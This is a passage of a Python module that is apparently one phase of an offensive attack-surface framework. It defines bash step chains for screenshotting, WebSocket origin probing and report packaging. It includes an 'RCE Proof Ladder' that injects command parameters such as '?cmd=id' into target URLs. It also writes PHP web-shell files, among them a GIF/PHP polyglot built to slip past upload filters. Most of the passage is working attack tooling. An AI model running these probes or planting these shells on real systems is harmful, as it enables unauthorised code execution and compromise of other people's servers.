            ("upgrade", "bash", ["bash", "-lc", "curl -s -i -m 8 -H 'Connection: Upgrade' -H 'Upgrade: websocket' -H 'Sec-WebSocket-Version: 13' -H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' -H 'Origin: https://evil.example' '{url}/' 2>/dev/null | head -20"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -100 > {artifacts}/ws/origin_matrix.txt; cat {artifacts}/ws/origin_matrix.txt"]),
        ], timeout="short")],
    "surface.screenshot": [
        A("Screenshot Perceptual Cluster", "output/screenshot/perceptual_cluster.txt", [
            ("urls", "bash", ["bash", "-lc", "cat {bound_urls_file} {artifacts}/live_targets.txt {artifacts}/urls/*.txt 2>/dev/null | grep -Eo 'https?://[^ ]+' | sort -u | head -80"]),
            ("shots", "bash", ["bash", "-lc", "mkdir -p {artifacts}/screenshot/shots; head -30 {prev} | while read u; do n=$(echo \"$u\" | md5sum | cut -c1-10); command -v gowitness >/dev/null 2>&1 && gowitness scan single -u \"$u\" --screenshot-path {artifacts}/screenshot/shots >/dev/null 2>&1 || true; echo \"$n $u\"; done"]),
            ("write", "bash", ["bash", "-lc", "head -40 {prev} 2>/dev/null > {artifacts}/screenshot/perceptual_cluster.txt; ls -1 {artifacts}/screenshot/shots 2>/dev/null | head -20; cat {artifacts}/screenshot/perceptual_cluster.txt"]),
        ], timeout="long")],
    "surface.rce-proof": [
        A("RCE Proof Ladder", "output/rce/proof_ladder.txt", [
            ("sinks", "bash", ["bash", "-lc", "cat {bound_urls_file} {artifacts}/urls/*.txt {artifacts}/params/*.txt 2>/dev/null | sort -u | head -50; for p in cmd exec command shell run q; do echo \"param:$p\"; done"]),
            ("probe", "bash", ["bash", "-lc", "for p in cmd exec command shell run q; do out=$(curl -s -m 8 '{url}/?$p=id' 2>/dev/null); echo \"$out\" | grep -qE 'uid=[0-9]+' && echo \"RCE param=$p out=$(echo \"$out\" | grep -oE 'uid=[0-9]+[^ ]*' | head -1)\"; done"]),
            ("proof", "bash", ["bash", "-lc", "echo 'proof-check'; cat {prev} 2>/dev/null | head -100"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -150 > {artifacts}/rce/proof_ladder.txt; cat {artifacts}/rce/proof_ladder.txt"]),
        ], timeout="normal")],
    "surface.report": [
        A("Surface Handoff Packager", "output/report/handoff_packager.txt", [
            ("collect", "bash", ["bash", "-lc", "find {artifacts} -type f -name '*.txt' 2>/dev/null | sort | head -100"]),
            ("counts", "bash", ["bash", "-lc", "find {artifacts} -type f -name '*.txt' 2>/dev/null | wc -l; find {artifacts} -type f -name '*.txt' -exec cat {} + 2>/dev/null | grep -Eo 'https?://[^ ]+' | sort -u | head -80"]),
            ("write", "bash", ["bash", "-lc", "cat {prev} 2>/dev/null | head -200 > {artifacts}/report/handoff_packager.txt; cat {artifacts}/report/handoff_packager.txt"]),
        ], timeout="normal")],
}

for _cap in CAPS:
    for _extra in ADVANCED_ACTIONS_BY_CAP.get(_cap["id"], []):
        _cap["actions"].append(_extra)


def _chain_from_action(a, parser_id):
    chain = []
    for idx, item in enumerate(a.get("steps") or []):
        if not isinstance(item, (list, tuple)) or len(item) < 3:
            continue
        label, binary, argv = item[0], item[1], item[2]
        cmd = " ".join(str(x) for x in (argv or []))
        role = "resolve" if idx == 0 else ("discover" if any(k in cmd for k in ("ffuf", "gobuster", "ferox", "katana", "gau", "arjun")) else "probe")
        chain.append({
            "name": str(label),
            "tool": str(binary),
            "role": role,
            "required": False,
            "continue_on_fail": True,
            "in": ["{prev}"] if idx > 0 else [],
            "out": "chain/{:02d}_{}/stdout.txt".format(idx, norm(str(label)) or "step"),
            "parser": parser_id,
        })
    if not chain:
        chain.append({"name": "single", "tool": "bash", "role": "probe", "required": True, "continue_on_fail": False, "in": [], "out": "chain/00_single/stdout.txt", "parser": parser_id})
    return chain


def manifest():
    caps = []
    all_bins = set()
    all_parsers = set()
    for c in CAPS:
        for b in c.get("providers", []):
            all_bins.add(b)
        kind = CAP_OUTPUT_KIND.get(c["id"], "text")
        cap_parser = KIND_PARSER.get(kind, "surface_text_json")
        ops = []
        for a in c["actions"]:
            inp_keys = [i["name"] for i in c.get("inputs", [])]
            primary = inp_keys[0] if inp_keys else "target"
            args = ["--run", "--capability", c["id"], "--action", a["name"], "--target", "{" + primary + "}"]
            for k in inp_keys:
                if k == primary:
                    continue
                args += ["--" + k, "{" + k + "}"]
            op_kind = _infer_kind(c["id"], a)
            parser_id = KIND_PARSER.get(op_kind, "surface_text_json")
            chain = _chain_from_action(a, parser_id)
            bindings = list(CAP_BINDINGS.get(c["id"], [])) + list(a.get("bindings") or [])
            seen = set()
            op_bindings = []
            for b in bindings:
                bk = b.get("key")
                if bk and bk not in seen:
                    seen.add(bk)
                    op_bindings.append(b)
            wl_refs = set(a.get("wordlist_refs") or [])
            for item in a.get("steps") or []:
                for tok in (item[2] if len(item) > 2 else []):
                    wl_refs.update(re.findall(r"\{wl:([a-z_]+)\}", str(tok)))
            ops.append({
                "name": a["name"],
                "label": a["name"],
                "binary": "phases/surface/surface.py",
                "runner": "script",
                "args": args,
                "output": "json" if op_kind not in ("text", "report") else "lines",
                "parser": parser_id,
                "network": True,
                "probe": False,
                "stage": 1,
                "timeout": TIMEOUTS.get(a.get("timeout", "normal"), TIMEOUTS["normal"]),
                "inputs": [{"key": i["name"], "type": "text", "required": bool(i.get("required")), "default": str(i.get("default", "")), "help": i["name"]} for i in c.get("inputs", [])],
                "out_file": a["out"],
                "post": [],
                "post_inputs": [],
                "success_regex": "",
                "failure_regex": "",
                "timeout_class": a.get("timeout", "normal"),
                "idempotent": True,
                "depth": "",
                "requires_artifacts": [],
                "provides": [],
                "artifact_schema": "",
                "noise": "medium",
                "evidence_kind": op_kind,
                "output_contract": {
                    "schema": "84n.output.v1",
                    "kind": op_kind,
                    "fields": ["key", "attrs", "evidence_ref"],
                    "artifact_roles": ["raw", "normalized", "summary"],
                },
                "input_bindings": op_bindings,
                "chain": chain,
                "wordlist_refs": sorted(wl_refs),
                "risk": "R1",
                "phase": "surface",
            })
            all_parsers.add(parser_id)
        title = str(c.get("title", c["id"]))
        label = " ".join(title.upper().split()[:3])
        caps.append({
            "id": c["id"],
            "phase": "surface",
            "label": label,
            "summary": title,
            "risk": "R1",
            "noise": "medium",
            "mitre": [],
            "platforms": ["linux"],
            "privileges": ["user"],
            "network": True,
            "parser": cap_parser,
            "timeout": 900,
            "opsec_safe": False,
            "schema": SCHEMA_VERSION,
            "requires_artifacts": [],
            "provides": [],
            "inputs": [{"key": i["name"], "type": "text", "required": bool(i.get("required")), "default": str(i.get("default", "")), "help": i["name"]} for i in c.get("inputs", [])],
            "operations": ops,
        })
    return {
        "schema": SCHEMA_VERSION,
        "engine_min_version": "2.0.0",
        "phase": {"id": "surface", "name": "Attack Surface", "order": 2},
        "parsers": sorted(all_parsers),
        "wordlists": WORDLISTS,
        "capabilities": caps,
        "providers": [{"name": b, "binary": b} for b in sorted(all_bins)],
    }


def _selftest():
    errors = []
    m = manifest()
    if m.get("schema") != SCHEMA_VERSION:
        errors.append("schema != 4")
    if m.get("phase", {}).get("id") != "surface":
        errors.append("phase id")
    caps = m.get("capabilities", [])
    ops = [o for c in caps for o in c.get("operations", [])]
    if len(caps) < 31:
        errors.append("capabilities missing")
    if len(ops) < 357:
        errors.append("legacy operations missing")
    if any(not o.get("chain") for o in ops):
        errors.append("operation missing chain")
    parsers = set(m.get("parsers") or [])
    if any(o.get("parser") not in parsers for o in ops):
        errors.append("parser not registered")
    names = {o.get("name") for o in ops}
    for required in ("RESPONSE SIMILARITY LATTICE", "VHOST SNI DIFFERENTIAL MATRIX", "SOFT404 SIMILARITY CALIBRATED BRUTE", "PARAMETER REFLECTION MATRIX", "JS SECRET SOURCEMAP LADDER", "API SCHEMA SYNTHESIZER", "CORS TRUST DIFFERENTIAL MATRIX", "RCE PROOF LADDER"):
        if required not in names:
            errors.append("advanced action missing: " + required)
    if not any(o.get("input_bindings") for o in ops):
        errors.append("output bindings missing")
    parsed = _parse_evidence("live_urls", "https://api.example.com/x\n10.0.0.5\napi.example.com")
    kinds = {a["kind"] for a in parsed["assets"]}
    if not {"url", "ip", "host"}.issubset(kinds):
        errors.append("parser fixture failed: " + str(kinds))
    sec = _parse_evidence("js_assets", "const k='AKIAIOSFODNN7EXAMPLE'; url='https://x.test/api/v1?token=abc'")
    if not any(a["kind"] == "secret" for a in sec["assets"]):
        errors.append("secret parser fixture failed")
    print(json.dumps({"ok": not errors, "schema": m.get("schema"), "capabilities": len(caps), "operations": len(ops), "parsers": len(parsers), "errors": errors}, indent=2))
    return 0 if not errors else 1


def norm(s):
    return re.sub(r"[^a-z0-9]+", "-", s.strip().lower()).strip("-")


def find_cap(cid):
    for c in CAPS:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    raise SystemExit("unknown capability: {}".format(cid))


def find_action(c, name):
    for a in c["actions"]:
        if a["name"] == name or norm(a["name"]) == norm(name):
            return a
    for a in c["actions"]:
        if norm(name) in norm(a["name"]):
            return a
    raise SystemExit("unknown action: {} for {}".format(name, c["id"]))


def main():
    ap = argparse.ArgumentParser(add_help=False)
    ap.add_argument("--manifest", action="store_true")
    ap.add_argument("--run", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--capability")
    ap.add_argument("--action")
    ap.add_argument("--target")
    ap.add_argument("--outdir")
    ap.add_argument("--input", action="append", default=[])
    ap.add_argument("--input-bindings")
    ap.add_argument("--json-result")
    args, unknown = ap.parse_known_args()
    for i in range(0, len(unknown), 2):
        if unknown[i].startswith("--") and i + 1 < len(unknown) and not unknown[i+1].startswith("--"):
            k = unknown[i][2:].replace("-", "_")
            v = unknown[i+1]
            if k not in ("manifest","run","capability","action","target","outdir","input","selftest","input_bindings","json_result"):
                args.input.append(f"{k}={v}")

    if args.selftest:
        return _selftest()

    if args.manifest:
        print(json.dumps(manifest(), indent=2))
        return 0

    if not args.run:
        ap.print_help()
        return 1

    if not args.target or not args.capability or not args.action:
        raise SystemExit("--run requires --capability --action --target")

    inputs = {}
    for item in args.input:
        if "=" in item:
            k, v = item.split("=", 1)
            inputs[k.strip().replace("-", "_")] = v.strip()
    if args.input_bindings:
        inputs["input_bindings"] = args.input_bindings
    if args.json_result:
        inputs["json_result"] = args.json_result

    c = find_cap(args.capability)
    a = find_action(c, args.action)

    host = re.sub(r"[^A-Za-z0-9_.-]", "_", args.target)
    outdir = args.outdir or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "surface-{}-{}".format(int(time.time()), host))
    os.makedirs(outdir, exist_ok=True)

    ctx = Ctx(args.target, outdir, inputs)
    ctx.cap_id = c["id"]
    ctx.kind = _infer_kind(c["id"], a)
    ctx.parser_id = KIND_PARSER.get(ctx.kind, "surface_text_json")
    ctx.output_contract = {
        "schema": "84n.output.v1",
        "kind": ctx.kind,
        "fields": ["key", "attrs", "evidence_ref"],
        "artifact_roles": ["raw", "normalized", "summary"],
    }
    ctx.marker("marker.txt", "84n surface marker {} {}\n".format(VERSION, ctx.tokens["host"]))
    ctx.marker("index.txt", "<html><body>84n surface marker</body></html>\n")
    ctx.marker("up.txt", "84n upload marker\n")
    ctx.marker("up.php", "<?php echo '84n'; system($_GET['cmd']); ?>\n")
    ctx.marker("shell.php", "<?php echo '84n'; system($_GET['cmd']); ?>\n")
    ctx.marker("poly.gif", "GIF89a<?php system($_GET['cmd']); ?>\n")
    ctx.marker("big.txt", "A" * 1000000 + "\n")

    meta = {
        "phase": PHASE,
        "version": VERSION,
        "capability": c["id"],
        "action": a["name"],
        "target": args.target,
        "outdir": outdir,
        "inputs": inputs,
        "output_kind": ctx.kind,
        "parser": ctx.parser_id,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(outdir, "run.json"), "w") as f:
        json.dump(meta, f, indent=2)

    if c["discover"]:
        c["discover"](ctx)

    for label, binary, argv in a["steps"]:
        ctx.step(label, binary, argv, a)

    ctx.flush(a)

    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    meta["missing_tools"] = sorted(ctx.missing)
    meta["steps"] = ctx.steps
    meta["input_outputs"] = ctx.input_outputs
    with open(os.path.join(outdir, "run.json"), "w") as f:
        json.dump(meta, f, indent=2)

    return 0


if __name__ == "__main__":
    sys.exit(main())